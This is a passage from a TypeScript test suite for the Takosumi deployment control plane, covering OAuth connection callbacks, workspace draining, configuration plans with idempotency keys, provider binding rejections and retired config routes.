      globalPassphrase: "account-oauth-normal-passphrase-0123456789",
    }),
    now: () => new Date("2026-09-10T00:00:00.000Z"),
    newId: () => connectionId,
    credentialRecipeResolver: (id) =>
      REFERENCE_CREDENTIAL_RECIPE_COMPOSITION.credentialRecipes.find(
        (recipe) => recipe.id === id,
      ),
    credentialDrivers:
      REFERENCE_CREDENTIAL_RECIPE_COMPOSITION.credentialRecipeDrivers,
    sourceCredentialDrivers:
      REFERENCE_CREDENTIAL_RECIPE_COMPOSITION.sourceCredentialDrivers,
  });
  const oauthHelpers = createConnectionOAuthHelpers(
    {
      stateSecret: "account-oauth-normal-state-secret",
      descriptors: [
        {
          id: "fixture",
          providerSource: "registry.opentofu.org/vercel/vercel",
          credentialRecipe: {
            id: "generic-env",
            authMode: "env",
            secretPartition: "provider-credentials",
          },
          clientId: "fixture-client",
          authorizationUrl: "https://provider.example.test/authorize",
          tokenUrl: "https://provider.example.test/token",
          redirectUri:
            "https://app.takosumi.test/api/v1/connections/oauth/fixture/callback",
          scopes: ["connections:write"],
          mapTokenResponse: ({ tokenResponse }) => ({
            VERCEL_API_TOKEN: String(tokenResponse.access_token ?? ""),
          }),
        },
      ],
    },
    (async () =>
      Response.json({ access_token: "oauth-normal-token" })) as typeof fetch,
  );
  if (!oauthHelpers?.fixture) throw new Error("fixture OAuth helper is missing");
  const { operations } = await createTakosumiService({
    authorizeInterfaceBearer: () => undefined,
    role: "takosumi-api",
    runtimeEnv: { TAKOSUMI_DEV_MODE: "1" },
    opentofuControlStore: deployStore,
    appOwnershipStore: new D1AppOwnershipStore(database, deployStore),
    opentofuConnectionVault: vault,
    connectionOAuthHelpers: oauthHelpers,
    ...REFERENCE_CREDENTIAL_RECIPE_COMPOSITION,
  });

  const startRequest = request(
    "POST",
    "/api/v1/connections/oauth/fixture/start",
    { cookie, body: { workspaceId, displayName: "Account OAuth Normal" } },
  );
  const startedResponse = await handleControlRoute({
    request: startRequest.request,
    url: startRequest.url,
    store: accountStore,
    operations,
  });
  expect(startedResponse?.status).toBe(200);
  const started = (await startedResponse?.json()) as { readonly state: string };
  expect(started.state).toContain(".");

  let registered: Awaited<ReturnType<typeof deployStore.getConnection>>;
  const callbackOperations: ControlPlaneOperations = pauseBeforeVerification ? {
    ...operations,
    async createConnection(input, authority, actorAccountId) {
      const result = await operations.createConnection(input, authority, actorAccountId);
      registered = structuredClone(result.connection);
      await deployStore.beginWorkspaceDraining(workspaceId, {
        workspaceId, managementState: "active", managementEpoch: 1,
      });
      await database.prepare("update workspaces set management_state = 'active', management_epoch = 3 where id = ?")
        .bind(workspaceId).run();
      return result;
    },
  } : operations;
  const callbackRequest = request(
    "GET",
    `/api/v1/connections/oauth/fixture/callback?code=fixture-code&state=${encodeURIComponent(started.state)}`,
  );
  const callbackResponse = await handleControlRoute({
    request: callbackRequest.request,
    url: callbackRequest.url,
    store: accountStore,
    operations: callbackOperations,
  });
  expect(callbackResponse?.status).toBe(303);
  expect(callbackResponse?.headers.get("location")).toContain(
    "connected=1",
  );
  expect(callbackResponse?.headers.get("location")).toContain(
    `connection_id=${connectionId}`,
  );
  expect(await deployStore.listConnections(workspaceId)).toHaveLength(1);
  expect(await deployStore.getSecretBlob(connectionId)).toBeDefined();
  expect(await deployStore.getWorkspaceManagement(workspaceId)).toEqual({
    workspaceId,
    managementState: "active",
    managementEpoch: pauseBeforeVerification ? 3 : 1,
  });
  if (pauseBeforeVerification) {
    expect(registered).toBeDefined();
    expect(await deployStore.getConnection(connectionId)).toEqual({
      ...registered,
      ownerAccountId: "user_test",
    });
    expect(callbackResponse?.headers.get("location")).toContain("connection_status=pending");
  }
});
}

test("repository install UX refuses a Workspace drain captured before async preparation", async () => {
  const fixture = await reAdoptionRouteFixture("source-management-admission", {
    genericDefault: true,
  });
  const before = await fixture.deployStore.listInstallConfigs(
    fixture.seeded.workspace.id,
  );
  const originalGetWorkspaceManagement =
    fixture.deployStore.getWorkspaceManagement.bind(fixture.deployStore);
  let drained = false;
  fixture.deployStore.getWorkspaceManagement = async (workspaceId) => {
    const management = await originalGetWorkspaceManagement(workspaceId);
    if (
      !drained &&
      management?.managementState === "active" &&
      management.workspaceId === workspaceId
    ) {
      drained = true;
      const result = await fixture.deployStore.beginWorkspaceDraining(
        workspaceId,
        {
          workspaceId,
          managementState: "active",
          managementEpoch: management.managementEpoch,
        },
      );
      expect(result.status).toBe("started");
    }
    return management;
  };
  try {
    const rejected = await controlJson<{
      readonly error: {
        readonly code: string;
        readonly details?: { readonly reason?: string };
      };
    }>(
      {
        operations: fixture.operations,
        store: fixture.accountStore,
        cookie: fixture.cookie,
        method: "POST",
        path: `/api/v1/sources/${fixture.seeded.source.id}/compatibility-check`,
        body: {
          sourceSnapshotId: fixture.seeded.snapshot.id,
          capsuleName: "source-management-admission",
          compileInstallUx: true,
        },
      },
      409,
    );
    expect(rejected.error).toMatchObject({
      code: "failed_precondition",
      details: { reason: "workspace_management_admission_conflict" },
    });
  } finally {
    fixture.deployStore.getWorkspaceManagement = originalGetWorkspaceManagement;
  }
  expect(drained).toBe(true);
  expect(
    await fixture.deployStore.getWorkspaceManagement(
      fixture.seeded.workspace.id,
    ),
  ).toMatchObject({ managementState: "draining", managementEpoch: 2 });
  expect(
    await fixture.deployStore.listInstallConfigs(fixture.seeded.workspace.id),
  ).toEqual(before);
});

test("account Workspace inventory follows real active membership pagination", async () => {
  const accountStore = new InMemoryAccountsStore();
  const cookie = seedSession(accountStore);
  const deployStore = new InMemoryOpenTofuControlStore();
  const { operations } = await createTakosumiService({
    authorizeInterfaceBearer: () => undefined,
    role: "takosumi-api",
    runtimeEnv: { TAKOSUMI_DEV_MODE: "1" },
    opentofuControlStore: deployStore,
  });

  const first = await operations.workspaces.createWorkspace({
    handle: "inventory-first",
    displayName: "Inventory first",
    type: "personal",
    ownerUserId: "user_test",
  });
  const archived = await operations.workspaces.createWorkspace({
    handle: "inventory-archived",
    displayName: "Inventory archived",
    type: "organization",
    ownerUserId: "user_test",
  });
  await operations.workspaces.updateWorkspace(archived.id, { archived: true });

  const firstPage = await controlJson<{
    readonly kind: string;
    readonly workspaces: readonly { readonly id: string }[];
    readonly total: number;
    readonly returned: number;
    readonly limit: number;
    readonly truncated: boolean;
    readonly nextCursor?: string;
  }>(
    {
      operations,
      store: accountStore,
      cookie,
      method: "GET",
      path: "/api/v1/views/workspaces.v1?limit=1",
    },
    200,
  );
  expect(firstPage.kind).toBe("takosumi.account-workspace-inventory@v1");
  expect(firstPage.total).toBe(2);
  expect(firstPage.returned).toBe(1);
  expect(firstPage.limit).toBe(1);
  expect(firstPage.truncated).toBe(true);
  expect(firstPage.nextCursor).toBeString();

  const secondPage = await controlJson<typeof firstPage>(
    {
      operations,
      store: accountStore,
      cookie,
      method: "GET",
      path: `/api/v1/views/workspaces.v1?limit=1&cursor=${encodeURIComponent(firstPage.nextCursor!)}`,
    },
    200,
  );
  expect(secondPage.kind).toBe(firstPage.kind);
  expect(secondPage.total).toBe(2);
  expect(secondPage.returned).toBe(1);
  expect(secondPage.limit).toBe(1);
  expect(secondPage.truncated).toBe(false);
  expect(secondPage.nextCursor).toBeUndefined();
  expect(new Set([
    firstPage.workspaces[0]?.id,
    secondPage.workspaces[0]?.id,
  ])).toEqual(new Set([first.id, archived.id]));
  expect(
    firstPage.workspaces.some((workspace) => workspace.id === archived.id) ||
      secondPage.workspaces.some((workspace) => workspace.id === archived.id),
  ).toBe(true);
});

test("capsule configuration Plan atomically preserves authority and replays one PlanRun", async () => {
  const genericInputs: readonly RepositoryInstallUxInput[] = [
    {
      name: "public_url",
      source: { kind: "user" },
      type: "string",
      required: true,
      label: { ja: "公開URL", en: "Public URL" },
    },
    {
      name: "api_token",
      source: { kind: "user" },
      type: "string",
      required: true,
      secret: true,
      label: { ja: "APIトークン", en: "API token" },
    },
  ];
  const fixture = await reAdoptionRouteFixture("configuration-plan", {
    genericDefault: true,
    currentVariableMapping: { api_token: "previous-secret-value" },
    repositoryInputs: genericInputs,
  });
  const current = await fixture.operations.capsules.getInstallConfig(
    fixture.seeded.capsule.installConfigId,
  );
  await fixture.operations.capsules.putInstallConfig({
    ...current,
    modulePath: "deploy/opentofu/cloudflare",
    internal: {
      reason: "per_install_overrides",
      genericOpenTofuVariableContractDigest:
        await testGenericOpenTofuVariableContractDigest(
          genericInputs,
          "deploy/opentofu/cloudflare",
        ),
      genericOpenTofuSourceSnapshotId: fixture.seeded.snapshot.id,
    },
  });
  const sourceSnapshot = await fixture.operations.getSourceSnapshot(
    fixture.seeded.snapshot.id,
  );
  await fixture.deployStore.putSourceSnapshot({
    ...sourceSnapshot,
    repositoryManifest: { status: "absent" },
  });
  await seedProviderConnections(fixture.deployStore, fixture.seeded.capsule);
  const bindingSet = await fixture.operations.capsules.getProviderBindingSetByCapsule(
    fixture.seeded.capsule.id,
    fixture.seeded.capsule.environment,
  );
  if (!bindingSet) throw new Error("fixture ProviderBindingSet is missing");
  const authorityGuard = await readReAdoptionGuard(fixture);
  const body = {
    variablePatch: {
      set: {
        public_url: "https://configured.takosumi.test",
        api_token: "replacement-secret-value",
      },
      remove: [],
    },
    providerBindings: bindingSet.bindings,
    interfaceBlueprints: [],
    expected: { authorityGuard },
  };
  const path = `/api/v1/capsules/${fixture.seeded.capsule.id}/configuration-plans`;
  const first = await controlJson<CapsuleConfigurationPlanResponse>(
    {
      operations: fixture.operations,
      store: fixture.accountStore,
      cookie: fixture.cookie,
      method: "POST",
      path,
      headers: { "idempotency-key": "configuration-plan-v1" },
      body,
    },
    201,
  );
  expect(first.configurationPlan.replayed).toBe(false);
  expect(JSON.stringify(first)).not.toContain("replacement-secret-value");
  expect(first.configurationPlan.planRunId).toMatch(/^plan_[0-9a-f]{16}$/u);
  expect(first.links.run).toBe(`/api/v1/runs/${first.configurationPlan.planRunId}`);
  expect(first.capsule.installConfigId).toBe(
    first.configurationPlan.targetInstallConfigId,
  );
  const target = await fixture.operations.capsules.getInstallConfig(
    first.configurationPlan.targetInstallConfigId,
  );
  expect(target.variableMapping).toMatchObject({
    public_url: "https://configured.takosumi.test",
    api_token: "replacement-secret-value",
  });
  expect(target.internal?.reAdoption?.targetProviderBindingSet).toEqual(
    expect.objectContaining({ bindings: bindingSet.bindings }),
  );
  expect(JSON.stringify(target)).not.toContain("[REDACTED]");
  const replay = await controlJson<CapsuleConfigurationPlanResponse>(
    {
      operations: fixture.operations,
      store: fixture.accountStore,
      cookie: fixture.cookie,
      method: "POST",
      path,
      headers: { "idempotency-key": "configuration-plan-v1" },
      body,
    },
    200,
  );
  expect(replay.configurationPlan.replayed).toBe(true);
  expect(replay.configurationPlan.planRunId).toBe(
    first.configurationPlan.planRunId,
  );
  const configurationRuns = (
    await fixture.operations.listRuns(fixture.seeded.workspace.id)
  ).filter((run) => run.id === first.configurationPlan.planRunId);
  expect(configurationRuns).toHaveLength(1);
  // The Plan records that a configuration change made it, so a failed apply
  // is retried as a settings change rather than a plan of the default ref.
  expect(configurationRuns[0]?.origin).toEqual({ kind: "configuration" });

  const changedBody = await controlJson<{
    readonly error: { readonly code: string };
  }>(
    {
      operations: fixture.operations,
      store: fixture.accountStore,
      cookie: fixture.cookie,
      method: "POST",
      path,
      headers: { "idempotency-key": "configuration-plan-v1" },
      body: {
        ...body,
        variablePatch: {
          set: { public_url: "https://a-different-value.takosumi.test" },
          remove: [],
        },
      },
    },
    409,
  );
  expect(changedBody.error.code).toBe("idempotency_conflict");

  const changedKey = await controlJson<{
    readonly error: { readonly code: string };
  }>(
    {
      operations: fixture.operations,
      store: fixture.accountStore,
      cookie: fixture.cookie,
      method: "POST",
      path,
      headers: { "idempotency-key": "configuration-plan-different-key-v1" },
      body,
    },
    409,
  );
  expect(changedKey.error.code).toBe("failed_precondition");
  expect(
    (await fixture.operations.listRuns(fixture.seeded.workspace.id)).filter(
      (run) => run.type === "plan",
    ),
  ).toHaveLength(1);
});

/** A revision coordinator row for a configuration fixture's Capsule. */
async function putConfigurationFixtureRevisionRow(
  fixture: Awaited<ReturnType<typeof reAdoptionRouteFixture>>,
  id: string,
  change: (row: StoredGitInstallPlan) => StoredGitInstallPlan = (row) => row,
): Promise<void> {
  // The Capsule as it is now (the fixture rebinds its InstallConfig).
  const capsule = await fixture.operations.capsules.getCapsule(fixture.seeded.capsule.id);
  const authority = await fixture.operations.workspaces.captureManagementAuthority(
    capsule.workspaceId,
  );
  const now = new Date().toISOString();
  const row: StoredGitInstallPlan = {
    id,
    workspaceId: capsule.workspaceId,
    workspaceManagementAuthority: authority,
    createdBy: "user_test",
    actorSubject: "user_test",
    idempotencyKeyHash: `key_${id}`,
    requestDigest: `digest_${id}`,
    operation: "revision",
    source: { name: "app", url: "https://git.example.com/takos/app.git", ref: "v2", path: "." },
    capsule: { name: capsule.name, environment: capsule.environment },
    options: {},
    revision: {
      targetRef: "v2",
      base: {
        capsuleStateGeneration: capsule.currentStateGeneration,
        installConfigId: capsule.installConfigId,
        installConfigDigest: "sha256:config",
      },
    },
    sourceId: capsule.sourceId,
    capsuleId: capsule.id,
    installConfigId: capsule.installConfigId,
    phase: "syncing_source",
    generation: 0,
    createdAt: now,
    updatedAt: now,
  };
  expect((await fixture.operations.gitInstallPlans.create(change(row), authority)).status)
    .toBe("created");
}

test("configuration changes wait only for a version change that is still being prepared", async () => {
  const busy = await configurationPlanRouteFixture("configuration-plan-revision-preparing");
  await putConfigurationFixtureRevisionRow(busy.fixture, "rp_config_preparing");
  const refused = await controlJson<{
    readonly error: { readonly code: string; readonly details?: { readonly reason?: string } };
  }>(
    {
      operations: busy.fixture.operations,
      store: busy.fixture.accountStore,
      cookie: busy.fixture.cookie,
      method: "POST",
      path: busy.path,
      headers: { "idempotency-key": "configuration-plan-revision-preparing" },
      body: busy.body,
    },
    409,
  );
  expect(refused.error.details?.reason).toBe("capsule_install_config_rebind_busy");

  // Rows that can no longer create a Plan, or already created one, are what
  // the app page shows as not updating; none of them blocks a settings change.
  const free = await configurationPlanRouteFixture("configuration-plan-revision-left-behind");
  const idle = new Date(Date.now() - GIT_REVISION_PREPARATION_STALL_AFTER_MS - 60_000).toISOString();
  await putConfigurationFixtureRevisionRow(free.fixture, "rp_config_planned", (row) => ({
    ...row,
    phase: "planning",
    planRunId: "plan_left_in_planning",
  }));
  await putConfigurationFixtureRevisionRow(free.fixture, "rp_config_idle", (row) => ({
    ...row,
    createdAt: idle,
    updatedAt: idle,
  }));
  await putConfigurationFixtureRevisionRow(free.fixture, "rp_config_moved_base", (row) => ({
    ...row,
    revision: {
      ...row.revision!,
      base: { ...row.revision!.base, capsuleStateGeneration: row.revision!.base.capsuleStateGeneration - 1 },
    },
  }));
  // A settings change rebound the Capsule since (same generation).
  await putConfigurationFixtureRevisionRow(free.fixture, "rp_config_rebound", (row) => ({
    ...row,
    installConfigId: "icfg_before_settings",
    revision: {
      ...row.revision!,
      base: { ...row.revision!.base, installConfigId: "icfg_before_settings" },
    },
  }));
  await putConfigurationFixtureRevisionRow(free.fixture, "rp_config_failed", (row) => ({
    ...row,
    phase: "failed",
    diagnostic: { code: "revision_identity_changed", message: "The pinned base changed." },
    completedAt: row.updatedAt,
  }));
  const planned = await controlJson<CapsuleConfigurationPlanResponse>(
    {
      operations: free.fixture.operations,
      store: free.fixture.accountStore,
      cookie: free.fixture.cookie,
      method: "POST",
      path: free.path,
      headers: { "idempotency-key": "configuration-plan-revision-left-behind" },
      body: free.body,
    },
    201,
  );
  expect(planned.configurationPlan.planRunId).toMatch(/^plan_/u);
});

test("completed configuration Plan replay ignores later Source deactivation and management drain", async () => {
  const { fixture, path, body } = await configurationPlanRouteFixture(
    "configuration-plan-source-disabled-replay",
  );
  const first = await controlJson<CapsuleConfigurationPlanResponse>(
    {
      operations: fixture.operations,
      store: fixture.accountStore,
      cookie: fixture.cookie,
      method: "POST",
      path,
      headers: { "idempotency-key": "configuration-plan-source-disabled-v1" },
      body,
    },
    201,
  );

  const authorityBeforeReplay = await configurationAuthoritySnapshot(fixture);
  const source = await fixture.deployStore.getSource(
    fixture.seeded.capsule.sourceId,
  );
  if (!source) throw new Error("fixture Source is missing");
  await fixture.deployStore.putSource({
    ...source,
    status: "disabled",
    updatedAt: "2026-09-04T00:00:00.001Z",
  });
  await fixture.deployStore.beginWorkspaceDraining(fixture.seeded.workspace.id, {
    workspaceId: fixture.seeded.workspace.id,
    managementState: "active",
    managementEpoch: 1,
  });

  const replay = await controlJson<CapsuleConfigurationPlanResponse>(
    {
      operations: fixture.operations,
      store: fixture.accountStore,
      cookie: fixture.cookie,
      method: "POST",
      path,
      headers: { "idempotency-key": "configuration-plan-source-disabled-v1" },
      body,
    },
    200,
  );
  expect(replay.configurationPlan).toMatchObject({
    replayed: true,
    planRunId: first.configurationPlan.planRunId,
    targetInstallConfigId: first.configurationPlan.targetInstallConfigId,
  });
  expect(await configurationAuthoritySnapshot(fixture)).toEqual(
    authorityBeforeReplay,
  );
  expect(
    (await fixture.operations.listRuns(fixture.seeded.workspace.id)).filter(
      (run) => run.type === "plan",
    ),
  ).toHaveLength(1);
});

test("capsule configuration Plan requires a successful exact compatibility declaration", async () => {
  const { fixture, path, body } = await configurationPlanRouteFixture(
    "configuration-plan-failed-compatibility",
  );
  const beforeCapsule = await fixture.operations.capsules.getCapsule(
    fixture.seeded.capsule.id,
  );
  const beforeConfigs = await fixture.deployStore.listInstallConfigs(
    fixture.seeded.workspace.id,
  );
  fixture.runner.readCapsuleSourceFiles = () =>
    Promise.reject(new Error("simulated compatibility failure"));

  const rejected = await controlJson<{
    readonly error: { readonly code: string; readonly details?: { reason?: string } };
  }>(
    {
      operations: fixture.operations,
      store: fixture.accountStore,
      cookie: fixture.cookie,
      method: "POST",
      path,
      headers: {
        "idempotency-key": "configuration-plan-failed-compatibility-v1",
      },
      body,
    },
    409,
  );
  expect(rejected.error).toMatchObject({
    code: "failed_precondition",
    details: { reason: "capsule_configuration_identity_conflict" },
  });
  expect(
    await fixture.operations.capsules.getCapsule(fixture.seeded.capsule.id),
  ).toEqual(beforeCapsule);
  expect(
    await fixture.deployStore.listInstallConfigs(fixture.seeded.workspace.id),
  ).toEqual(beforeConfigs);
  expect(
    (await fixture.operations.listRuns(fixture.seeded.workspace.id)).filter(
      (run) => run.type === "plan",
    ),
  ).toEqual([]);
});

for (const providerFailure of [
  "provider source mismatch",
  "revoked connection",
  "duplicate provider identity",
] as const) {
  test(`capsule configuration Plan rejects ${providerFailure} before changing deployment authority`, async () => {
    const { fixture, path, body } = await configurationPlanRouteFixture(
      `configuration-plan-provider-${providerFailure.replaceAll(" ", "-")}`,
    );
    const binding = body.providerBindings[0];
    if (!binding) throw new Error("fixture ProviderBinding is missing");
    if (providerFailure === "revoked connection") {
      const connection = await fixture.deployStore.getConnection(
        binding.connectionId,
      );
      if (!connection) throw new Error("fixture ProviderConnection is missing");
      await fixture.deployStore.putConnection({
        ...connection,
        status: "revoked",
        revokedAt: "2026-09-04T00:00:00.000Z",
        updatedAt: "2026-09-04T00:00:00.000Z",
      });
    }
    const providerBindings = providerFailure === "provider source mismatch"
      ? [{
          ...binding,
          provider: "registry.opentofu.org/hashicorp/aws",
          moduleLocalName: "aws",
        }]
      : providerFailure === "duplicate provider identity"
        ? [binding, { ...binding }]
        : [binding];
    const before = await configurationAuthoritySnapshot(fixture);

    const rejected = await controlJson<{
      readonly error: { readonly code: string; readonly details?: { reason?: string } };
    }>(
      {
        operations: fixture.operations,
        store: fixture.accountStore,
        cookie: fixture.cookie,
        method: "POST",
        path,
        headers: {
          "idempotency-key":
            `configuration-plan-provider-${providerFailure.replaceAll(" ", "-")}-v1`,
        },
        body: { ...body, providerBindings },
      },
      409,
    );
    expect(rejected.error.code).toBe("failed_precondition");
    expect(await configurationAuthoritySnapshot(fixture)).toEqual(before);
    expect(
      (await fixture.operations.listRuns(fixture.seeded.workspace.id)).filter(
        (run) => run.type === "plan",
      ),
    ).toEqual([]);
  });
}

test("capsule configuration Plan resolves installing_principal before sealing its successor", async () => {
  const { fixture, path, body } = await configurationPlanRouteFixture(
    "configuration-plan-installing-principal",
  );
  const response = await controlJson<CapsuleConfigurationPlanResponse>(
    {
      operations: fixture.operations,
      store: fixture.accountStore,
      cookie: fixture.cookie,
      method: "POST",
      path,
      headers: {
        "idempotency-key": "configuration-plan-installing-principal-v1",
      },
      body: {
        ...body,
        interfaceBlueprints: [configurationInstallingPrincipalBlueprint()],
      },
    },
    201,
  );
  const successor = await fixture.operations.capsules.getInstallConfig(
    response.configurationPlan.targetInstallConfigId,
  );
  expect(successor.interfaceBlueprints?.[0]?.bindings?.[0]).toEqual({
    key: "installer",
    subjectRef: { kind: "Principal", id: "user_test" },
    permissions: ["ui.open"],
    delivery: { type: "none" },
  });
  expect(JSON.stringify(successor.interfaceBlueprints)).not.toContain(
    "installing_principal",
  );
});

test("capsule configuration Plan rejects an installing_principal placeholder without exact Capsule principal before mutation", async () => {
  const { fixture, path, body } = await configurationPlanRouteFixture(
    "configuration-plan-missing-installing-principal",
  );
  const current = await fixture.operations.capsules.getCapsule(
    fixture.seeded.capsule.id,
  );
  const { installingPrincipalId: _installingPrincipalId, ...withoutPrincipal } =
    current;
  await fixture.deployStore.putCapsule(withoutPrincipal);
  const before = await configurationAuthoritySnapshot(fixture);

  const rejected = await controlJson<{
    readonly error: { readonly code: string; readonly details?: { reason?: string } };
  }>(
    {
      operations: fixture.operations,
      store: fixture.accountStore,
      cookie: fixture.cookie,
      method: "POST",
      path,
      headers: {
        "idempotency-key":
          "configuration-plan-missing-installing-principal-v1",
      },
      body: {
        ...body,
        expected: { authorityGuard: await readReAdoptionGuard(fixture) },
        interfaceBlueprints: [configurationInstallingPrincipalBlueprint()],
      },
    },
    409,
  );
  expect(rejected.error).toBeDefined();
  expect(await configurationAuthoritySnapshot(fixture)).toEqual(before);
  expect(
    (await fixture.operations.listRuns(fixture.seeded.workspace.id)).filter(
      (run) => run.type === "plan",
    ),
  ).toEqual([]);
});

test("Workspace Capsule POST is retired after authorization without creating readable unmarked values", async () => {
  const fixture = await reAdoptionRouteFixture("retired-capsule-create");
  const path = `/api/v1/workspaces/${fixture.seeded.workspace.id}/capsules`;
  const foreignCookie = seedSession(
    fixture.accountStore,
    "user_retired_capsule_create_foreign",
  );
  const before = await stableJsonDigest({
    capsules: await fixture.operations.capsules.listCapsules(
      fixture.seeded.workspace.id,
    ),
    installConfigs: await fixture.operations.capsules.listInstallConfigs(
      fixture.seeded.workspace.id,
      { includeInternal: true },
    ),
  });
  const dispatch = async (cookie: string | undefined) => {
    const built = request("POST", path, {
      ...(cookie ? { cookie } : {}),
      body: {
        name: "forbidden-unmarked-value",
        environment: "production",
        sourceId: fixture.seeded.source.id,
        installConfigId: fixture.seeded.installConfig.id,
        vars: { public_secret: "must-never-become-readable" },
      },
    });
    const response = await handleControlRoute({
      request: built.request,
      url: built.url,
      store: fixture.accountStore,
      operations: fixture.operations,
    });
    if (!response) throw new Error("retired Capsule create was not dispatched");
    return response;
  };

  const unauthenticated = await dispatch(undefined);
  expect(unauthenticated.status).toBe(401);
  expect(unauthenticated.headers.get("allow")).toBeNull();
  const unauthorized = await dispatch(foreignCookie);
  expect(unauthorized.status).toBe(403);
  expect(unauthorized.headers.get("allow")).toBeNull();
  const retired = await dispatch(fixture.cookie);
  expect(retired.status).toBe(405);
  expect(retired.headers.get("allow")).toBe("GET");

  const list = await controlJson<{ readonly capsules: readonly { id: string }[] }>(
    {
      operations: fixture.operations,
      store: fixture.accountStore,
      cookie: fixture.cookie,
      method: "GET",
      path,
    },
    200,
  );
  expect(list.capsules.some((capsule) => capsule.id === fixture.seeded.capsule.id)).toBe(
    true,
  );
  expect(
    await stableJsonDigest({
      capsules: await fixture.operations.capsules.listCapsules(
        fixture.seeded.workspace.id,
      ),
      installConfigs: await fixture.operations.capsules.listInstallConfigs(
        fixture.seeded.workspace.id,
        { includeInternal: true },
      ),
    }),
  ).toBe(before);
});

test("retired public config mutations return 405 for unmarked rows after authorization and preserve authority", async () => {
  const fixture = await reAdoptionRouteFixture("retired-public-unmarked");
  const marked = await fixture.operations.capsules.getInstallConfig(
    fixture.seeded.capsule.installConfigId,
  );
  const { internal: _internal, ...unmarked } = marked;
  await fixture.deployStore.putInstallConfig(unmarked);
  const shared: InstallConfig = {
    id: "cfg_shared_retired_public_unmarked",
    name: "shared-retired-public-unmarked",
    variableMapping: { untouched: "shared-value" },
    outputAllowlist: {},
    policy: {},
    createdAt: "2026-09-04T00:00:00.000Z",
    updatedAt: "2026-09-04T00:00:00.000Z",
  };
  await fixture.deployStore.putInstallConfig(shared);
  const beforeBinding = await fixture.operations.capsules
    .getProviderBindingSetByCapsule(
      fixture.seeded.capsule.id,
      fixture.seeded.capsule.environment,
    );
  const before = {
    config: await stableJsonDigest(unmarked),
    shared: await stableJsonDigest(shared),
    binding: beforeBinding ? await stableJsonDigest(beforeBinding) : undefined,
    epoch: await fixture.operations.capsules.getCapsuleExecutionAuthorityEpoch(
      fixture.seeded.capsule.id,
    ),
  };
  const dispatch = async (
    cookie: string | undefined,
    method: "PATCH" | "PUT",
    path: string,
  ) => {
    const built = request(method, path, {
      ...(cookie ? { cookie } : {}),
      body:
        method === "PATCH"
          ? { variableMapping: { changed: "must-not-persist" } }
          : { bindings: [] },
    });
    const response = await handleControlRoute({
      request: built.request,
      url: built.url,
      store: fixture.accountStore,
      operations: fixture.operations,
    });
    if (!response) throw new Error("retired public route was not dispatched");
    return response;
  };

  for (const configId of [unmarked.id, shared.id]) {
    const unauthenticated = await dispatch(
      undefined,
      "PATCH",
      `/api/v1/capsule-configs/${configId}`,
    );
    expect(unauthenticated.status).toBe(401);
    expect(unauthenticated.headers.get("allow")).toBeNull();

    const authorized = await dispatch(
      fixture.cookie,
      "PATCH",
      `/api/v1/capsule-configs/${configId}`,
    );
    expect(authorized.status).toBe(405);
    expect(authorized.headers.get("allow")).toBe("GET");
    expect((await authorized.json()).error.code).toBe("method_not_allowed");
  }

  const foreignPatch = await dispatch(
    fixture.foreignCookie,
    "PATCH",
    `/api/v1/capsule-configs/${unmarked.id}`,
  );
  expect(foreignPatch.status).toBe(403);
  expect(foreignPatch.headers.get("allow")).toBeNull();

  const unauthenticatedPut = await dispatch(
    undefined,
    "PUT",
    `/api/v1/capsules/${fixture.seeded.capsule.id}/provider-bindings`,
  );
  expect(unauthenticatedPut.status).toBe(401);
  expect(unauthenticatedPut.headers.get("allow")).toBeNull();
  const foreignPut = await dispatch(
    fixture.foreignCookie,
    "PUT",
    `/api/v1/capsules/${fixture.seeded.capsule.id}/provider-bindings`,
  );
  expect(foreignPut.status).toBe(403);
  expect(foreignPut.headers.get("allow")).toBeNull();
  const authorizedPut = await dispatch(
    fixture.cookie,
    "PUT",
    `/api/v1/capsules/${fixture.seeded.capsule.id}/provider-bindings`,
  );
  expect(authorizedPut.status).toBe(405);
  expect(authorizedPut.headers.get("allow")).toBe("GET");
  expect((await authorizedPut.json()).error.code).toBe("method_not_allowed");

  expect(
    await stableJsonDigest(
      await fixture.operations.capsules.getInstallConfig(unmarked.id),
    ),
  ).toBe(before.config);
  expect(
    await stableJsonDigest(
      await fixture.operations.capsules.getInstallConfig(shared.id),
    ),
  ).toBe(before.shared);
  const afterBinding = await fixture.operations.capsules
    .getProviderBindingSetByCapsule(
      fixture.seeded.capsule.id,
      fixture.seeded.capsule.environment,
    );
  expect(afterBinding ? await stableJsonDigest(afterBinding) : undefined).toBe(
    before.binding,
  );
  expect(
    await fixture.operations.capsules.getCapsuleExecutionAuthorityEpoch(
      fixture.seeded.capsule.id,
    ),
  ).toBe(before.epoch);
});

test("Capsule config PATCH is retired for a configuration-plan-owned generic row", async () => {
  const fixture = await reAdoptionRouteFixture(
    "configuration-patch-authority",
    { genericDefault: true },
  );
  const current = await fixture.operations.capsules.getInstallConfig(
    fixture.seeded.capsule.installConfigId,
  );
  const marked = await fixture.operations.capsules.putInstallConfig({
    ...current,
    modulePath: "deploy/opentofu/cloudflare",
    internal: {
      reason: "per_install_overrides",
      genericOpenTofuVariableContractDigest: `sha256:${"8".repeat(64)}`,
      genericOpenTofuSourceSnapshotId: fixture.seeded.snapshot.id,
    },
  });
  const [beforeDigest, beforeEpoch] = await Promise.all([
    stableJsonDigest(marked),
    fixture.operations.capsules.getCapsuleExecutionAuthorityEpoch(
      fixture.seeded.capsule.id,
    ),
  ]);

  const rejected = await controlJson<{
    readonly error: {
      readonly code: string;
      readonly details?: { readonly reason?: string };
    };
  }>(
    {
      operations: fixture.operations,
      store: fixture.accountStore,
      cookie: fixture.cookie,
      method: "PATCH",
      path: `/api/v1/capsule-configs/${marked.id}`,
      body: {
        variableMapping: {
          public_url: "https://bypassed-authority.takosumi.test",
        },
      },
    },
    405,
  );
  expect(rejected.error).toMatchObject({
    code: "method_not_allowed",
  });
  expect(
    await stableJsonDigest(
      await fixture.operations.capsules.getInstallConfig(marked.id),
    ),
  ).toBe(beforeDigest);
  expect(
    await fixture.operations.capsules.getCapsuleExecutionAuthorityEpoch(
      fixture.seeded.capsule.id,
    ),
  ).toBe(beforeEpoch);
});

test("Capsule config PATCH is retired for an immutable re-adopted successor", async () => {
  const fixture = await reAdoptionRouteFixture(
    "configuration-patch-readopted",
  );
  const authorityGuard = await readReAdoptionGuard(fixture);
  const adopted = await controlJson<{
    readonly installConfigReAdoption: {
      readonly targetInstallConfigId: string;
    };
  }>(
    {
      operations: fixture.operations,
      store: fixture.accountStore,
      cookie: fixture.cookie,
      method: "POST",
      path:
        `/api/v1/capsules/${fixture.seeded.capsule.id}/install-config-re-adoptions`,
      headers: { "idempotency-key": "configuration-patch-readopted-v1" },
      body: reAdoptionBody(fixture, authorityGuard),
    },
    200,
  );
